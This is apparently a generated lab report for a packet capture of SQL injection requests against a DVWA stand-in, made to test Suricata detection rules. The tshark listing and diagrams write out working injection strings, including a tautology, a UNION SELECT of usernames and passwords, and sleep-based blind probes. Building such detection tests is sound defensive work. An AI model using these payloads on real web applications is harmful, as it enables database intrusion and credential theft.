# attack.pcap

<!-- Written by cyberlab 1.5.0 on 2026-12-02T20:20:53Z; regenerate with: cyberlab doc <lab> attack.pcap -->

13 GET /vulnerabilities/sqli/?id=<injection>; rule 1092010 (SQLi pattern in the normalized URI) fires.

| | |
|---|---|
| Mission | Traces of SQL injection against the DVWA SQL Injection module (GET and POST id) and of normal DVWA use, for Suricata rules 1092010 and 1092011 |
| Standards | [T1190](https://attack.mitre.org/techniques/T1190/), [CAPEC-66](https://capec.mitre.org/data/definitions/66.html), [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| Lab | `t1190-sqli` |
| Origin | **lab capture** |
| Created | 2026-12-02T20:20:51Z |
| Frames | 130 (ether, pcap) |
| Duration | 2.416706 seconds (first packet 2026-12-02 20:20:43.346664 UTC) |
| Size | 16751 bytes |
| SHA-256 | `2106c258af02e69edfe14276e28e63688e3d2a2a2f96bb384823c9eeb99e62b9` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.5.0 |

## Who is who

**Attacker `172.22.0.2`** (lab service `generator`, `python:3.12-slim`) attacks **Victim `172.22.0.1`** (lab service `victim`, `nginx:1.27-alpine`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.22.0.2<br/>service generator<br/>python:3.12-slim"]
    n1["Victim<br/>172.22.0.1<br/>service victim<br/>nginx:1.27-alpine"]
  end
  n0 -- "78 frames" --> n1
  n1 -- "52 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.22.0.2` | `8a:e2:96:d9:d0:66` | `generator` (`python:3.12-slim`) | 78 | 52 | Docker, while the lab ran |
| Victim | `172.22.0.1` | `d6:21:7a:27:e6:77` | `victim` (`nginx:1.27-alpine`) | 52 | 78 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1190](https://attack.mitre.org/techniques/T1190/) | Exploit Public-Facing Application (https://attack.mitre.org/techniques/T1190/, fetched 2026-12-02) |
| Attack pattern (CAPEC) | [CAPEC-66](https://capec.mitre.org/data/definitions/66.html) | SQL Injection (https://capec.mitre.org/data/definitions/66.html, fetched 2026-12-02 |
| Weakness (CWE) | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) | (not checked) |

> Entries marked *not checked* could not be opened at their official source when the brief was written: confirm them before relying on them.

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** CAPEC-66 and the DVWA SQL Injection module (vulnerabilities/sqli, parameter id, GET at low security and POST at medium) → the lab sends classic tautology, UNION, time-based and comment-terminated injections as DVWA would receive them

## What it contains

- **Protocol:** HTTP over TCP 80 (cleartext)
- **Made for:** suricata-rule-generator (unattended, issue #91 benchmark): test_rule.sh --attack/--benign per rule, suricata.sh probe
- **Mission scope:** SQL injection in HTTP request parameters (URI query and form body) against a web server, for Suricata SQLi rules
- **Requested:** 2026-12-02: suricata-rule-generator request for issue #91 → attack.pcap, attack-post.pcap, benign.pcap

### Exchange

30 of 130 frames, in order (TCP SYN/ACK, FIN and ACK segments without payload left out), from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.22.0.2
  participant p1 as Victim<br/>172.22.0.1
  p0->>p1: [1] 0.000 s TCP 56068 → 80 [SYN]
  p0->>p1: [4] 0.000 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+or+#37;271#37;27#37;3D#37;271…
  p1-->>p0: [6] 0.000 s HTTP HTTP/1.1 200 OK
  p0->>p1: [11] 0.202 s TCP 56074 → 80 [SYN]
  p0->>p1: [14] 0.202 s HTTP GET /vulnerabilities/sqli/?id=#37;25#37;27+or+#37;270#37;27#37;3D#37;…
  p1-->>p0: [16] 0.202 s HTTP HTTP/1.1 200 OK
  p0->>p1: [21] 0.403 s TCP 56078 → 80 [SYN]
  p0->>p1: [24] 0.404 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+union+select+use…
  p1-->>p0: [26] 0.404 s HTTP HTTP/1.1 200 OK
  p0->>p1: [31] 0.605 s TCP 56080 → 80 [SYN]
  p0->>p1: [34] 0.605 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+UNION+ALL+SELECT…
  p1-->>p0: [36] 0.605 s HTTP HTTP/1.1 200 OK
  p0->>p1: [41] 0.806 s TCP 56094 → 80 [SYN]
  p0->>p1: [44] 0.806 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+and+sleep#37;285#37;29…
  p1-->>p0: [46] 0.806 s HTTP HTTP/1.1 200 OK
  p0->>p1: [51] 1.008 s TCP 56102 → 80 [SYN]
  p0->>p1: [54] 1.008 s HTTP GET /vulnerabilities/sqli/?id=1+AND+1#37;3D1#amp;Submit=Su…
  p1-->>p0: [56] 1.008 s HTTP HTTP/1.1 200 OK
  p0->>p1: [61] 1.209 s TCP 56104 → 80 [SYN]
  p0->>p1: [64] 1.209 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+order+by+3#37;23#amp;Su…
  p1-->>p0: [66] 1.209 s HTTP HTTP/1.1 200 OK
  p0->>p1: [71] 1.411 s TCP 56106 → 80 [SYN]
  p0->>p1: [74] 1.411 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+union+select+tab…
  p1-->>p0: [76] 1.411 s HTTP HTTP/1.1 200 OK
  p0->>p1: [81] 1.612 s TCP 56118 → 80 [SYN]
  p0->>p1: [84] 1.612 s HTTP GET /vulnerabilities/sqli/?id=1#37;27+and+#37;28select+1+…
  p1-->>p0: [86] 1.612 s HTTP HTTP/1.1 200 OK
  p0->>p1: [91] 1.813 s TCP 56130 → 80 [SYN]
  p0->>p1: [94] 1.813 s HTTP GET /vulnerabilities/sqli/?id=-1+union+select+#37;40#37;4…
  p1-->>p0: [96] 1.813 s HTTP HTTP/1.1 200 OK
  Note over p0,p1: 100 more frame(s) not drawn, 91 of them TCP SYN/ACK, FIN and ACK segments without payload
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.1 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.1", "0.2", "0.3", "0.4", "0.5", "0.6", "0.7", "0.8", "0.9", "1", "1.1", "1.2", "1.3", "1.4", "1.5", "1.6", "1.7", "1.8", "1.9", "2", "2.1", "2.2", "2.3", "2.4"]
  y-axis "frames"
  bar [10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10, 0, 10]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "TCP" : 104
  "HTTP" : 26
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:130 bytes:14647
  ip                                     frames:130 bytes:14647
    tcp                                  frames:130 bytes:14647
      http                               frames:26 bytes:7575
        data                             frames:13 bytes:2990
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.22.0.2           <-> 172.22.0.1                52 5668 bytes      78 8979 bytes     130 14 kB         0.000000000         2.4167
```

Packets (first 40 of 130) (`tshark -n -r attack.pcap`):

```text
    1   0.000000   172.22.0.2 → 172.22.0.1   TCP 74 56068 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2759888745 TSecr=0 WS=128
    2   0.000018   172.22.0.1 → 172.22.0.2   TCP 74 80 → 56068 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4076225384 TSecr=2759888745 WS=128
    3   0.000034   172.22.0.2 → 172.22.0.1   TCP 66 56068 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2759888745 TSecr=4076225384
    4   0.000089   172.22.0.2 → 172.22.0.1   HTTP 338 GET /vulnerabilities/sqli/?id=1%27+or+%271%27%3D%271&Submit=Submit HTTP/1.1 
    5   0.000096   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56068 [ACK] Seq=1 Ack=273 Win=64896 Len=0 TSval=4076225384 TSecr=2759888745
    6   0.000187   172.22.0.1 → 172.22.0.2   HTTP 230 HTTP/1.1 200 OK 
    7   0.000203   172.22.0.2 → 172.22.0.1   TCP 66 56068 → 80 [ACK] Seq=273 Ack=165 Win=64128 Len=0 TSval=2759888745 TSecr=4076225384
    8   0.001082   172.22.0.2 → 172.22.0.1   TCP 66 56068 → 80 [FIN, ACK] Seq=273 Ack=165 Win=64128 Len=0 TSval=2759888746 TSecr=4076225384
    9   0.001110   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56068 [FIN, ACK] Seq=165 Ack=274 Win=64896 Len=0 TSval=4076225385 TSecr=2759888746
   10   0.001130   172.22.0.2 → 172.22.0.1   TCP 66 56068 → 80 [ACK] Seq=274 Ack=166 Win=64128 Len=0 TSval=2759888746 TSecr=4076225385
   11   0.202016   172.22.0.2 → 172.22.0.1   TCP 74 56074 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2759888947 TSecr=0 WS=128
   12   0.202051   172.22.0.1 → 172.22.0.2   TCP 74 80 → 56074 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4076225586 TSecr=2759888947 WS=128
   13   0.202078   172.22.0.2 → 172.22.0.1   TCP 66 56074 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2759888947 TSecr=4076225586
   14   0.202151   172.22.0.2 → 172.22.0.1   HTTP 340 GET /vulnerabilities/sqli/?id=%25%27+or+%270%27%3D%270&Submit=Submit HTTP/1.1 
   15   0.202162   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56074 [ACK] Seq=1 Ack=275 Win=64896 Len=0 TSval=4076225586 TSecr=2759888947
   16   0.202324   172.22.0.1 → 172.22.0.2   HTTP 230 HTTP/1.1 200 OK 
   17   0.202357   172.22.0.2 → 172.22.0.1   TCP 66 56074 → 80 [ACK] Seq=275 Ack=165 Win=64128 Len=0 TSval=2759888947 TSecr=4076225586
   18   0.202733   172.22.0.2 → 172.22.0.1   TCP 66 56074 → 80 [FIN, ACK] Seq=275 Ack=165 Win=64128 Len=0 TSval=2759888947 TSecr=4076225586
   19   0.202794   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56074 [FIN, ACK] Seq=165 Ack=276 Win=64896 Len=0 TSval=4076225587 TSecr=2759888947
   20   0.202830   172.22.0.2 → 172.22.0.1   TCP 66 56074 → 80 [ACK] Seq=276 Ack=166 Win=64128 Len=0 TSval=2759888948 TSecr=4076225587
   21   0.403477   172.22.0.2 → 172.22.0.1   TCP 74 56078 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2759889148 TSecr=0 WS=128
   22   0.403500   172.22.0.1 → 172.22.0.2   TCP 74 80 → 56078 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4076225787 TSecr=2759889148 WS=128
   23   0.403519   172.22.0.2 → 172.22.0.1   TCP 66 56078 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2759889148 TSecr=4076225787
   24   0.403569   172.22.0.2 → 172.22.0.1   HTTP 364 GET /vulnerabilities/sqli/?id=1%27+union+select+user%2C+password+from+users%23&Submit=Submit HTTP/1.1 
   25   0.403577   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56078 [ACK] Seq=1 Ack=299 Win=64896 Len=0 TSval=4076225787 TSecr=2759889148
   26   0.403686   172.22.0.1 → 172.22.0.2   HTTP 230 HTTP/1.1 200 OK 
   27   0.403705   172.22.0.2 → 172.22.0.1   TCP 66 56078 → 80 [ACK] Seq=299 Ack=165 Win=64128 Len=0 TSval=2759889148 TSecr=4076225787
   28   0.403907   172.22.0.2 → 172.22.0.1   TCP 66 56078 → 80 [FIN, ACK] Seq=299 Ack=165 Win=64128 Len=0 TSval=2759889149 TSecr=4076225787
   29   0.403931   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56078 [FIN, ACK] Seq=165 Ack=300 Win=64896 Len=0 TSval=4076225788 TSecr=2759889149
   30   0.403951   172.22.0.2 → 172.22.0.1   TCP 66 56078 → 80 [ACK] Seq=300 Ack=166 Win=64128 Len=0 TSval=2759889149 TSecr=4076225788
   31   0.604565   172.22.0.2 → 172.22.0.1   TCP 74 56080 → 80 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=2759889349 TSecr=0 WS=128
   32   0.604586   172.22.0.1 → 172.22.0.2   TCP 74 80 → 56080 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4076225988 TSecr=2759889349 WS=128
   33   0.604610   172.22.0.2 → 172.22.0.1   TCP 66 56080 → 80 [ACK] Seq=1 Ack=1 Win=64256 Len=0 TSval=2759889349 TSecr=4076225988
   34   0.604656   172.22.0.2 → 172.22.0.1   HTTP 363 GET /vulnerabilities/sqli/?id=1%27+UNION+ALL+SELECT+NULL%2C+version%28%29--+-&Submit=Submit HTTP/1.1 
   35   0.604666   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56080 [ACK] Seq=1 Ack=298 Win=64896 Len=0 TSval=4076225988 TSecr=2759889349
   36   0.604796   172.22.0.1 → 172.22.0.2   HTTP 230 HTTP/1.1 200 OK 
   37   0.604822   172.22.0.2 → 172.22.0.1   TCP 66 56080 → 80 [ACK] Seq=298 Ack=165 Win=64128 Len=0 TSval=2759889350 TSecr=4076225989
   38   0.605024   172.22.0.2 → 172.22.0.1   TCP 66 56080 → 80 [FIN, ACK] Seq=298 Ack=165 Win=64128 Len=0 TSval=2759889350 TSecr=4076225989
   39   0.605054   172.22.0.1 → 172.22.0.2   TCP 66 80 → 56080 [FIN, ACK] Seq=165 Ack=299 Win=64896 Len=0 TSval=4076225989 TSecr=2759889350
   40   0.605075   172.22.0.2 → 172.22.0.1   TCP 66 56080 → 80 [ACK] Seq=299 Ack=166 Win=64128 Len=0 TSval=2759889350 TSecr=4076225989
… 90 more
```

</details>

## Mechanism: Mechanism

Who is who:
- generator: the attacker's browser or script, sending DVWA requests
- victim: web server (nginx standing in for DVWA)

DVWA builds its SQL query from the id parameter without escaping. The attacker closes the quoted value and appends SQL: a tautology (' or '1'='1), a UNION SELECT that returns other tables, a time delay (sleep), and a comment (#, -- ) to cut the rest of the query.

```mermaid
sequenceDiagram
  participant G as generator (attacker)
  participant V as victim (web app)
  G->>V: GET /vulnerabilities/sqli/?id=1%27+union+select+...
  V-->>G: 200 OK
  G->>V: POST /vulnerabilities/sqli/ id=1+union+select+...
  V-->>G: 200 OK
```

### In this trace

13 GET requests with injections in id.

```mermaid
flowchart LR
  A[attacker] -->|GET id=SQLi x13| V[victim]
```

### References

- T1190 Exploit Public-Facing Application: https://attack.mitre.org/techniques/T1190/
- CAPEC-66 SQL Injection: https://capec.mitre.org/data/definitions/66.html
- DVWA: https://github.com/digininja/DVWA

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "http.request.method == \"GET\"", "min": 13},
  {"filter": "http.request.uri contains \"/vulnerabilities/sqli/\"", "min": 13, "claim": "DVWA SQL injection module"},
  {"filter": "http.request.uri contains \"%27\"", "min": 9, "claim": "quote-based injections, URL-encoded"},
  {"filter": "lower(http.request.uri) contains \"union\"", "min": 5, "claim": "UNION-based injections"},
  {"filter": "lower(http.request.uri) contains \"sleep\"", "min": 2, "claim": "time-based blind injections"},
  {"filter": "http.response.code == 200", "min": 13}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 130 frames (1..10000)
- PASS 'http.request.method == "GET"' matches 13 frame(s), expected 13..∞
- PASS 'http.request.uri contains "/vulnerabilities/sqli/"' matches 13 frame(s), expected 13..∞ [claim: DVWA SQL injection module]
- PASS 'http.request.uri contains "%27"' matches 10 frame(s), expected 9..∞ [claim: quote-based injections, URL-encoded]
- PASS 'lower(http.request.uri) contains "union"' matches 5 frame(s), expected 5..∞ [claim: UNION-based injections]
- PASS 'lower(http.request.uri) contains "sleep"' matches 2 frame(s), expected 2..∞ [claim: time-based blind injections]
- PASS 'http.response.code == 200' matches 13 frame(s), expected 13..∞

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 8 checks, PASS"]
  s6["out/attack.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — HTTP framing and parsing by a real server stack (nginx), stdlib client
- **Server/client:** victim nginx:1.27-alpine (answers 200, executes nothing; stands in for DVWA, whose responses the rules do not read); generator python:3.12-slim http.client
- **Command:** `cyberlab run <lab> attack`
- **Environment:** `MODE=attack`, `PCAP=attack`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack.pcap tcp port 80` (network of `service:victim`) |
| generator | `python:3.12-slim` | `python /lab/client.py victim /lab/payloads/attack.jsonl` |
| victim | `nginx:1.27-alpine` | the image's default command |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:028317914509` | built locally (rebuild it from its Dockerfile) | linux/amd64 |
| `python:3.12-slim` | `sha256:5e2bdb1b0d54` | `python@sha256:5e2bdb1b0d542d5039cffb8181c65930093949194a65c365dfb1b0fe13a4fa5b` | linux/amd64 |
| `nginx:1.27-alpine` | `sha256:65645c7bb6a0` | `nginx@sha256:65645c7bb6a0661892a8b03b89d0743208a18dd2f3f17a54ef4b76fb8e2f2a10` | linux/amd64 |

- **Tools image:** `cyberlab/tools:local` `sha256:028317914509` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.9.3 on linux/x86_64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`client.py`](../client.py) | `01c108a66aea7645…` | same |
| [`docker-compose.yml`](../docker-compose.yml) | `6d4b7d7987d7f409…` | same |
| [`nginx.conf`](../nginx.conf) | `99e080523ec8d94a…` | same |
| [`payloads/attack-post.jsonl`](../payloads/attack-post.jsonl) | `5af3b22538d7ca15…` | same |
| [`payloads/attack.jsonl`](../payloads/attack.jsonl) | `a8bab890391a69d3…` | same |
| [`payloads/benign.jsonl`](../payloads/benign.jsonl) | `a0b8090684278e7c…` | same |

Generator output (last 13 lines of [`attack.generator.log`](attack.generator.log)):

```text
sqli-get-1: 200
sqli-get-2: 200
sqli-get-3: 200
sqli-get-4: 200
sqli-get-5: 200
sqli-get-6: 200
sqli-get-7: 200
sqli-get-8: 200
sqli-get-9: 200
sqli-get-10: 200
sqli-get-11: 200
sqli-get-12: 200
sqli-get-pct: 200
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.5.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`t1190-sqli`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack` with the copy as `<lab-dir>`. It regenerates `out/attack.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
